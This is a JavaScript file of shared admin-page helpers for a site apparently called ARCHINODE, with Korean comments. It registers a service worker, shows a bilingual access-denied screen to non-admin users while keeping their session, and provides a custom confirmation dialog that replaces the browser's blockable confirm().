// 검색창 안내용 — 등록된 캐시 이름 목록(아직 안 연 화면은 검색에 안 잡힌다는 것을 사용자가 알게)
function admSearchLoadedKinds() {
    var loaded = [], missing = [];
    for (var s = 0; s < ADM_SEARCH_SOURCES.length; s++) {
        (admGetCache(ADM_SEARCH_SOURCES[s].key) ? loaded : missing).push(ADM_SEARCH_SOURCES[s]);
    }
    return { loaded: loaded, missing: missing };
}

// ── 앱 설치(PWA)용 서비스워커 등록 (2026-09-12) — admin/sw.js 는 캐시를 하지 않는다(그 파일 주석 참고).
//    6개 어드민 페이지가 전부 admin/ 안이라 상대경로 'sw.js' 가 같다. https·localhost 에서만 동작하고
//    실패해도 어드민에는 영향이 없으므로 console.warn 만 남긴다(오류 던지지 않음).
if ('serviceWorker' in navigator) {
    window.addEventListener('load', function () {
        navigator.serviceWorker.register('sw.js', { scope: '/admin/' })
            .catch(function (e) { console.warn('[ARCHINODE admin] 서비스워커 등록 실패', e); });
    });
}


/* ── 권한 없음 안내 화면 (A-202 / R-068) ─────────────────────────────────
   로그인은 돼 있지만 관리자가 아닌 계정이 어드민 주소로 들어왔을 때.

   고친 것 두 가지.
   ① `dashboard.html` 만 `alert('Access denied. Admin only.')` 를 띄우고
      `auth.signOut()` 까지 했다. 나머지 6개 페이지는 안내만 하고 세션을
      건드리지 않았다 — 일곱 페이지가 서로 다르게 행동했다.
      **세션은 그대로 둔다.** 이 계정은 인증은 됐고 권한만 없다. 실제
      권한은 `firestore.rules` 의 `isAdmin()` 이 막으므로 클라이언트에서
      로그아웃시켜 얻는 보안은 없고, 전문가 회원은 주소를 잘못 눌렀다는
      이유로 하던 일을 잃는다. 관리자 자격을 박탈했을 때 세션까지 끊어야
      한다면 그건 Firebase 토큰 폐기로 할 일이고, 이 분기가 할 일이 아니다.
   ② 나머지 6개의 안내문은 영어 전용이었다("Access Denied" / "restricted
      to ARCHINODE editorial team"). 한국어·영어 짝으로 바꾸고, 같은 문구가
      6곳에 복사돼 있던 것을 여기 한 곳으로 모았다.

   돌아갈 곳을 준다 — 홈과 내 계정. 막다른 화면으로 끝내지 않는다.
   ──────────────────────────────────────────────────────────────────── */
function admAccessDenied(email) {
    /* `document.body.innerHTML = …` 로 갈아끼우지 않는다. 그러면 페이지 아래쪽
       스크립트가 나중에 찾는 요소(#csvBtn 등)가 사라져 콘솔에 TypeError 가 쌓이고,
       그 스크립트 블록의 나머지 등록도 거기서 멈춘다. 대신 body 직속 요소를 모두
       숨기고 안내만 덧붙인다 — DOM 은 남고 화면에는 안내만 보인다.
       #adminContent 만 숨기면 안 된다: 상단바와 aside#adminSidebar 가 그 밖에 있어
       어드민 메뉴 구조가 비관리자에게 그대로 노출된다 (6개 페이지 실측). */
    var kids = document.body.children;
    for (var i = 0; i < kids.length; i++) {
        var tag = kids[i].tagName;
        if (tag === 'SCRIPT' || tag === 'STYLE' || tag === 'TEMPLATE' || tag === 'LINK') continue;
        kids[i].style.display = 'none';
    }
    var box = document.createElement('div');
    var who = email
        ? '<p class="adm-denied-who">' + tSpan('Signed in as', '로그인된 계정') + ' <strong>' + escapeHtml(email) + '</strong></p>'
        : '';
    box.innerHTML =
        '<div class="adm-denied">'
      +   '<i class="fas fa-lock adm-denied-icon" aria-hidden="true"></i>'
      +   '<h1 ' + tAttr('Admin access only', '관리자 전용 화면입니다') + '>' + escapeHtml(t('Admin access only', '관리자 전용 화면입니다')) + '</h1>'
      +   '<p ' + tAttr('This page is for the ARCHINODE team. Your account is still signed in — nothing has changed.',
                        '이 화면은 아키노드 운영팀용입니다. 로그인은 그대로 유지되니 하던 일을 이어서 하실 수 있습니다.') + '>'
      +     escapeHtml(t('This page is for the ARCHINODE team. Your account is still signed in — nothing has changed.',
                         '이 화면은 아키노드 운영팀용입니다. 로그인은 그대로 유지되니 하던 일을 이어서 하실 수 있습니다.')) + '</p>'
      +   who
      +   '<div class="adm-denied-actions">'
      +     '<a class="adm-denied-btn adm-denied-btn-main" href="../index.html" ' + tAttr('Go to homepage', '홈으로') + '>' + escapeHtml(t('Go to homepage', '홈으로')) + '</a>'
      +     '<a class="adm-denied-btn" href="../auth/profile.html" ' + tAttr('My account', '내 계정') + '>' + escapeHtml(t('My account', '내 계정')) + '</a>'
      +   '</div>'
      + '</div>';
    document.body.appendChild(box);
}

/* ─────────────────────────────────────────────────────────────────────────
   A-560(브론즈 40차): 이 함수는 `admin/articles.html` **안에만** 있었다.
   그래서 나머지 쪽들은 기본 `confirm()` 을 그대로 썼다 — 크롬이 「추가
   대화상자 차단」을 걸면 `confirm()` 은 **언제나 false** 라, `if (!confirm(..)) return;`
   이 조용히 되돌아간다. 누른 사람은 눌렀다고 믿는데 아무 일도 안 일어난다.
   A-302(대시보드 승인)·A-309(articles 4곳)·A-487(공개 3곳)이 **같은 원인으로
   세 번** 고쳐졌고, A-302 에는 「승인이 활동 로그에 흔적조차 남지 않았다」는
   실측이 적혀 있다. 네 번째를 막으려고 공용 자리로 올린다.
   이 파일은 어드민 7쪽이 전부 싣는다.
   ───────────────────────────────────────────────────────────────────────── */
function admConfirm(title, message, okLabel) {
  return new Promise(function (resolve) {
    var wrap = document.createElement('div');
    wrap.setAttribute('role', 'dialog');
    wrap.setAttribute('aria-modal', 'true');
    wrap.style.cssText = 'position:fixed;inset:0;z-index:9999;background:rgba(32,28,24,.45);'
                       + 'display:flex;align-items:center;justify-content:center;padding:20px;';
    var box = document.createElement('div');
    box.style.cssText = 'background:#fdfbf7;border-radius:10px;max-width:460px;width:100%;'
                      + 'padding:26px 26px 22px;box-shadow:0 18px 50px rgba(0,0,0,.22);font-family:inherit;';
    var h = document.createElement('h3');
    h.textContent = title;
    h.style.cssText = 'margin:0 0 10px;font-size:1.05rem;color:#332e27;';
    var p = document.createElement('p');
    p.textContent = message;
    p.style.cssText = 'margin:0 0 20px;font-size:0.9rem;line-height:1.65;color:#5d564c;white-space:pre-line;';
    var row = document.createElement('div');
    row.style.cssText = 'display:flex;gap:8px;';
    var ok = document.createElement('button');
    ok.type = 'button'; ok.className = 'act-btn act-approve'; ok.textContent = okLabel || t('Continue', '계속');
    var no = document.createElement('button');
    no.type = 'button'; no.className = 'act-btn'; no.textContent = t('Cancel', '취소');
    no.style.cssText = 'background:#ede7dc;color:#403a30;';
    row.appendChild(ok); row.appendChild(no);
    box.appendChild(h); box.appendChild(p); box.appendChild(row);
    wrap.appendChild(box);
    document.body.appendChild(wrap);
    ok.focus();

    function done(v) {
      document.removeEventListener('keydown', onKey, true);
      if (wrap.parentNode) wrap.parentNode.removeChild(wrap);
      resolve(v);
    }
    function onKey(e) { if (e.key === 'Escape') { e.stopPropagation(); done(false); } }
    document.addEventListener('keydown', onKey, true);
    ok.onclick = function () { done(true); };
    no.onclick = function () { done(false); };
    wrap.onclick = function (e) { if (e.target === wrap) done(false); };
  });
}
